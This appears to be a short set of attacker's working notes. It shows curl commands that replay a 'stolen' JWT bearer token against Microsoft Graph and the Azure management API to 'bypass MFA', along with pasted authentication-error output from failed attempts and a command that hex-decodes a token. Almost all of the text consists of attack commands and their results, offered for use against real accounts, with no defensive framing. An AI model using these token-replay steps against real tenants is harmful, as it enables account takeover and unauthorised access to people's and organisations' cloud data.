`# Set the stolen token as a variable`
`export TOKEN="[Paste_Your_Full_JWT_Token_Here]"`

`# 1. Bypass MFA to read user profile (MS Graph)`
`curl -H "Authorization: Bearer $TOKEN" "https://graph.microsoft.com/v1.0/me"`

`# 2. Bypass MFA to list Azure Resources (ARM API)`
`# Note: This only works if the 'aud' in your token is https://management.azure.com/`
`curl -H "Authorization: Bearer $TOKEN" "https://management.azure.com/subscriptions?api-version=2020-01-01"`


***
Error
 curl -H "Authorization: Bearer $TOKEN222" "https://graph.microsoft.com/v1.0/me"
{"error":{"code":"InvalidAuthenticationToken","message":"Access token validation failure. Invalid audience.","innerError":{"date":"2026-03-19T19:33:05","request-id":"ee06db6d-12fc-4a47-9e6b-a487d7dec259","client-request-id":"ee06db6d-12fc-4a47-9e6b-a487d7dec259"}}}   


curl -H "Authorization: Bearer $TOKEN222" "https://management.azure.com/subscriptions?api-version=2020-01-01"
{"error":{"code":"InvalidAuthenticationTokenAudience","message":"The access token has been obtained for wrong audience or resource 'c44b4083-3bb0-49c1-b47d-974e53cbdf3c'. It should exactly match with one of the allowed audiences 'https://management.core.windows.net/','https://management.core.windows.net','https://management.azure.com/','https://management.azure.com'."}}                                                                                                                                                                                                                                         


echo "65794A...[PASTE_FULL_HEX_STRING]" | xxd -r -p